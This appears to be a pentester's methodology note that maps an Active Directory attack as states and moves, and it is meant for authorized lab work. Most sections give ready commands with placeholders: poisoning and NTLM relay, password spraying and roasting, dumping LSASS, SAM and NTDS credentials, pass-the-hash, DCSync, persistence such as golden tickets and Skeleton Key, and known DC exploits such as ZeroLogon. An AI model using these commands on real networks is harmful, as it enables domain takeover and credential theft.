---
title: "AD Attack Map"
description: "A state-machine view of an Active Directory engagement: where I am, what I can do from here, and where each technique lands me. Inspired by the OCD AD mindmap, written in my own workflow."
category_label: "Methodology"
---

The way I actually think on a domain is not "run the checklist top to bottom": it is
*"what state am I in, and which edges lead out of it?"*. This note is that map. Each
section is a **state** (what access I hold), and under it the **moves** available and
the **state they land me in**. It is deliberately shallow: for the one-liners see the
[AD Attack Primitives Cheatsheet]({{ '/notes/ad-attack-primitives/' | relative_url }}),
for the order and reasoning the
[AD Enumeration & Privesc SOP]({{ '/notes/ad-enumeration-sop/' | relative_url }}),
and for the tick-box version the
[Active Directory Compromise]({{ '/notes/cpts-ad-compromise/' | relative_url }}) playbook.

Structure and technique coverage here follow the excellent
[Orange Cyberdefense AD mindmap](https://orange-cyberdefense.github.io/ocd-mindmaps/).
Everything below is technique-level methodology for authorized, intentionally
vulnerable labs only. Commands use NetExec (`nxc`), Impacket, Certipy, BloodHound,
Rubeus and mimikatz, with placeholders like `<dc>`, `<user>`, `<pass>`.

> The one rule that beats every technique: **don't tunnel-vision.** If an edge
> stalls, go back to the map, pick another, and return later.

## The states

```
no creds ──► username only ──► valid creds ──► local admin on a host ──► domain admin
    │              │                 │                  │                     │
    └─ relay ──────┴──── roast/spray ┘    dump creds ───┘      DCSync ────────┘
```

Five states carry most engagements, with two lanes (**relay** and **ADCS**) that cut
across all of them.

---

## State: no credentials

I have network access and nothing else. Goal: a username, a hash, or a foothold.

- **Find the DC / domain.** `nslookup -type=SRV _ldap._tcp.dc._msdcs.<domain>`, reverse DNS, or `nxc smb <range>` to fingerprint hosts and read the domain name off SMB.
- **Scan.** Nmap TCP top-ports then full, plus **UDP** (88, 123, 389, 137). Work ports in numeric order.
- **Null / guest SMB.** `nxc smb <dc> -u '' -p ''` then `-u 'guest' -p ''`. Enumerate shares, users (`--users`, `--rid-brute`), password policy.
- **Anonymous LDAP.** `ldapsearch -x -H ldap://<dc> -s base`, then bind-less queries for users and descriptions.
- **OSINT usernames.** Build a name list, convert to likely `samAccountName` formats, validate with Kerbrute.

**Lands me in →** *username only* (a user list), or straight to *valid creds* if a share
or GPP leaks a password.

### Cross-cutting: the relay lane

I can usually start this with zero creds. See [the relay lane](#the-relay-lane) below:
poison with Responder/mitm6, coerce a machine account, relay the auth to SMB, LDAP or ADCS.

---

## State: username, no password

I have valid usernames. Goal: any credential material.

<details markdown="1">
<summary><strong>Roasting without a password</strong></summary>

- **AS-REP roast** users with pre-auth disabled: `nxc ldap <dc> -u <u> -p <p> --asreproast .` or `GetNPUsers.py <dom>/ -usersfile users.txt -format hashcat`. Deep-dive: [AS-REP Roasting]({{ '/notes/as-rep-roasting/' | relative_url }}).
- **Blind kerberoast** via an AS-REP-able account (no pre-auth): `GetUserSPNs.py -no-preauth "<asrep_user>" -usersfile users.txt -dc-host <dc> "<dom>"/`.

</details>

<details markdown="1">
<summary><strong>Poisoning (needs to be on-segment)</strong></summary>

- **LLMNR / NBT-NS / mDNS**: `responder -I eth0` to capture NetNTLMv1/v2.
- **IPv6**: `mitm6 -d <domain>` (DHCPv6 + rogue DNS), pairs with `ntlmrelayx`.

</details>

- **Password spray** (only after reading the lockout policy): `nxc smb <dc> -u users.txt -p '<Season+Year>' --no-bruteforce`. Spray slowly; one password across all users, not the reverse.

**Lands me in →** *valid creds* (cracked hash or sprayed password), or a captured
NetNTLM you either crack or feed to [the relay lane](#the-relay-lane).

---

## State: valid credentials

The richest state. A single low-priv account opens most of the map.

- **Enumerate everything authenticated:** users (`--users`), shares (`--shares`), password policy, delegation, ADCS. Full order in the [SOP]({{ '/notes/ad-enumeration-sop/' | relative_url }}).
- **BloodHound.** `bloodhound-python -d <dom> -u <u> -p <p> -c all -ns <dc>` (or SharpHound), then map **outbound** edges from every account I own. This is how I pick the next move instead of guessing.
- **Kerberoast** every SPN user: `nxc ldap <dc> -u <u> -p <p> --kerberoasting .`. Deep-dive: [Kerberoasting]({{ '/notes/kerberoasting/' | relative_url }}).
- **Hunt creds in shares / SYSVOL:** GPP `cpassword`, scripts with hardcoded creds, user profile files, `ConsoleHost_history.txt`, saved browser creds.
- **Spray newly found creds** across LDAP / SMB / WinRM / RDP with NetExec. Every credential is a spray seed.

From here the map forks into four lanes that each push toward admin:

| Lane | When BloodHound / enum shows | Jump to |
|---|---|---|
| **ACL abuse** | an edge (WriteOwner, GenericAll, ForceChangePassword, WriteDacl...) | [Permission moves](#permission-moves-acl--ace-abuse) |
| **Delegation** | unconstrained / constrained / RBCD flags | [Kerberos delegation](#kerberos-delegation) |
| **ADCS** | a vulnerable template or CA (`certipy find`) | [The ADCS lane](#the-adcs-lane-esc1-esc10) |
| **Known CVE** | unpatched DC / service | [Quick-win CVEs](#quick-win-cves) |

**Lands me in →** usually *local admin on a host* or directly *domain admin*.

---

## The relay lane

Cross-cutting. The flow is always **listen or coerce → relay the auth somewhere useful.**

1. **Get auth to come to me.**
   - Passive: `responder -I eth0` (disable its SMB/HTTP servers if you intend to relay).
   - Active coercion: PetitPotam, `printerbug.py`, or `coercer.py -u <u> -d <dom> -p <p> -t <target> -l <me>` to force a machine account to authenticate.
2. **Relay it** with `ntlmrelayx.py`:

| Relay to | Condition | Payoff |
|---|---|---|
| SMB (another host) | target SMB **not signed** (default on non-DCs) | exec / SAM dump; `--gen-relay-list` to find targets |
| LDAP(S) on DC | works with `--remove-mic` on NetNTLMv1 | add computer + **RBCD**, or **shadow credentials**, or escalate self |
| HTTP ADCS `certsrv` | web enrollment up | **ESC8**: get a DC/user cert, then PKINIT to its TGT |
| MSSQL | relayable SQL host | SOCKS in as the victim, `xp_cmdshell` |
| DCSync endpoint | relay DC01 auth to DC02 | `ntlmrelayx -t dcsync://<dc2>` straight to secrets |

Example ESC8: `ntlmrelayx.py -t http://<dc>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support`, coerce the DC, take the cert, `certipy auth -pfx <cert>` for the TGT, then [DCSync](#state-domain-admin).

**Lands me in →** a machine/DC TGT, RBCD foothold, or shadow creds: typically a fast path to *domain admin*.

---

## Permission moves (ACL / ACE abuse)

BloodHound hands me the edge; the action is mechanical. One-liners live in the
[cheatsheet]({{ '/notes/ad-attack-primitives/' | relative_url }}); the map of edges:

- **On a user:** `GenericAll`/`GenericWrite` → set a password, add an SPN (targeted Kerberoast), or **shadow credentials** (quieter, survives resets, beats uncrackable AES hashes). `ForceChangePassword` → reset it.
- **On a group:** `GenericAll`/`WriteProperty (Self-Membership)` → add myself. `WriteOwner` → take ownership, grant myself `GenericAll`, then add myself.
- **On a computer:** `GenericAll`/`GenericWrite` → `msDS-KeyCredentialLink` (shadow creds) or configure **RBCD**.
- **WriteDacl on the domain root** → grant myself **DCSync**.
- **LAPS read** (`ReadLAPSPassword` edge) → recover the local admin password of that host.
- **GPO (`GenericWrite` on a GPO)** → push a scheduled task / local-admin add to every linked computer.
- **DNSAdmins** → load a malicious DLL into the DNS service (CVE-2021-40469).

**Lands me in →** another account, local admin on a host, or DCSync.

---

## Kerberos delegation

- **Unconstrained:** owning a host with this flag, coerce a DC to authenticate to it, capture its TGT from memory (`Rubeus monitor` / `sekurlsa::tickets`), then pass-the-ticket. If the coerced machine is a DC → DCSync.
- **Constrained (`msDS-AllowedToDelegateTo`):** `Rubeus s4u` / `getST.py -impersonate administrator` to mint a service ticket as any user. Abuse `altservice` to swap CIFS/HOST/LDAP on the same host.
- **RBCD (`msDS-AllowedToActOnBehalfOfOtherIdentity`):** with write over the target, add a computer account I control, set it as the delegate, then `getST.py -self -impersonate administrator`.

**Lands me in →** admin on the delegated target, or a DC TGT.

---

## The ADCS lane (ESC1-ESC10)

Enumerate first: `certipy find -u <u>@<dom> -p <p> -dc-ip <dc> -vulnerable`.
Quick index of the escalation each ESC abuses:

| ESC | Flaw | Move |
|---|---|---|
| ESC1 | template allows requester-supplied SAN + client auth | request a cert as `administrator` |
| ESC2 | Any Purpose / SubCA EKU | use the cert broadly |
| ESC3 | enrollment-agent template | request on-behalf-of a privileged user |
| ESC4 | write access over a template | rewrite it to be ESC1, exploit, restore |
| ESC5 | PKI object ACL | take over CA objects |
| ESC6 | CA has `EDITF_ATTRIBUTESUBJECTALTNAME2` | SAN on any client-auth template |
| ESC7 | Manage CA / Manage Certs | approve your own request / enable a template |
| ESC8 | HTTP web enrollment | **NTLM relay** (see the relay lane) |
| ESC9 / ESC10 | weak cert mapping | shadow-cred + UPN swap to impersonate |

Then `certipy auth -pfx <cert>.pfx -dc-ip <dc>` to turn the cert into a TGT / NT hash.
ESC1 one-liner is in the [cheatsheet]({{ '/notes/ad-attack-primitives/' | relative_url }}).

**Lands me in →** a TGT or NT hash for a privileged account.

---

## State: local admin on a host

Either I escalated locally or I landed here as a service account. Goal: credential
material to move on. Local-privesc routes:

- **`SeImpersonate`/`SeAssignPrimaryToken`** (IIS/MSSQL service accounts) → PrintSpoofer, or Rogue/Juicy Potato on older hosts.
- **`SeBackupPrivilege`** → `reg save` SAM+SYSTEM, offline `secretsdump` (works even if the priv shows *Disabled*). See [Windows Privesc]({{ '/notes/cpts-windows-privesc/' | relative_url }}).
- **UAC bypass** (FodHelper, WSReset), **AppLocker/CLM bypass** (`C:\Windows\Tasks`, InstallUtil, MSBuild), **AMSI bypass** when tooling is blocked.
- **HiveNightmare (CVE-2021-36934)**, **SMBGhost (CVE-2020-0796)** where unpatched.

### Harvest credentials from the host

| Source | Command | Yields |
|---|---|---|
| LSASS | `lsassy -d <dom> -u <u> -p <p> <ip>` / `sekurlsa::logonpasswords` | plaintext, NT hashes, TGTs |
| SAM | `nxc smb <ip> -u <u> -p <p> --sam` | local NT hashes |
| LSA secrets | `nxc smb <ip> -u <u> -p <p> --lsa` | service-account creds, machine acct |
| DPAPI | `DonPAPI <dom>/<u>:<p>@<ip>` | browser/cred-vault secrets |
| Cached logons | secretsdump cached | MsCache2 (slow to crack) |

**Lands me in →** new credentials to [spray and move](#state-lateral-movement). If I pulled
a Domain Admin token or the DC's machine account, jump to [domain admin](#state-domain-admin).

---

## State: lateral movement

Any time I hold a secret, I test exec across the domain. The secret dictates the tool:

| I hold | Technique | Tooling |
|---|---|---|
| password | plain auth | `psexec.py` / `wmiexec.py` / `evil-winrm` / `xfreerdp` |
| NT hash | **Pass-the-Hash** | `-hashes :<hash>` on the Impacket tools, `evil-winrm -H`. Deep-dive: [Pass-the-Hash]({{ '/notes/pass-the-hash/' | relative_url }}) |
| NT hash / AES key | **Overpass-the-Hash / PTK** | `getTGT.py -hashes` or `Rubeus asktgt`, then use the TGT |
| TGT / TGS (.ccache/.kirbi) | **Pass-the-Ticket** | `export KRB5CCNAME=`, Impacket `-k -no-pass` |
| PFX certificate | **Pass-the-Certificate** | `certipy auth -pfx` → hash/TGT |

Always re-run NetExec with the new secret over SMB/WinRM/RDP/LDAP to find where it is
local admin. Replay local-admin hashes on sibling hosts.

**Lands me in →** more hosts, each a fresh [local-admin](#state-local-admin-on-a-host) harvest point.

---

## Quick-win CVEs

Classic "check these early" misconfigurations and unpatched bugs:

- **ZeroLogon (CVE-2020-1472)** `zerologon-scan`, then the safe relay method (`ntlmrelayx -t dcsync://`) rather than the destructive reset.
- **NoPac / SamAccountName (CVE-2021-42278/42287)** `nxc smb <dc> -M nopac` → impersonate a DC → DCSync.
- **PrintNightmare (CVE-2021-1675/34527)** remote DLL load for SYSTEM.
- **Certifried (CVE-2022-26923)** machine-account + ADCS → DC cert.
- **PetitPotam (CVE-2021-36942)** unauth coercion, pairs with ESC8.
- **MS14-068** `goldenPac.py` on ancient DCs.
- **GPP / MS14-025** `findstr /S /I cpassword \\<fqdn>\sysvol\*.xml`.
- **EternalBlue (MS17-010)** on legacy hosts.

**Lands me in →** often *domain admin* in a single step.

---

## State: domain admin

The goal state. Confirm and loot:

- **DCSync:** `secretsdump '<dom>/<u>:<p>'@<dc>` or `mimikatz lsadump::dcsync /user:<dom>\krbtgt`. Deep-dive: [DCSync]({{ '/notes/dcsync/' | relative_url }}).
- **Full NTDS:** `nxc smb <dc> -u <u> -p <p> --ntds`, or `ntdsutil` IFM + offline `secretsdump`.
- Grab `krbtgt` (for golden tickets) and the DC machine/AES keys.

### Persistence (lab practice only, note it and move on)

- **Golden ticket** (krbtgt key), **Silver ticket** (service key), **Diamond / Sapphire** (stealthier TGT forgery). See [Golden Ticket]({{ '/notes/golden-ticket/' | relative_url }}) and [Silver Ticket]({{ '/notes/silver-ticket/' | relative_url }}).
- **DSRM**, **Skeleton Key**, **Custom SSP**, **Golden Certificate** (stolen CA key), **DCShadow**, or a crafted ACL on the domain root.

---

## Crossing trusts (forest / domain)

Domain Admin is not always the end: map trusts with `Get-DomainTrustMapping`.

- **Child to parent (same forest):** forge a golden ticket with an **extra SID** of the Enterprise Admins group (`-519`) via SID history. `mimikatz kerberos::golden ... /sids:<RootDomainSID>-519`.
- **Forest to forest:** abuse `TREAT_AS_EXTERNAL` / SID history for groups with RID > 1000 (SID filtering permitting), **MSSQL trusted links** (`Get-SQLServerLinkCrawl`), or **ForeignGroupMember** edges in BloodHound.
- **Unconstrained delegation on a trusting DC** + coercion can bridge forests.

**Lands me in →** Enterprise Admin. Then, as the mindmap puts it, good luck for the report.

---

All of the above is generic, authorized-lab methodology. No exam content, no lab
solutions: the map, not the answers.
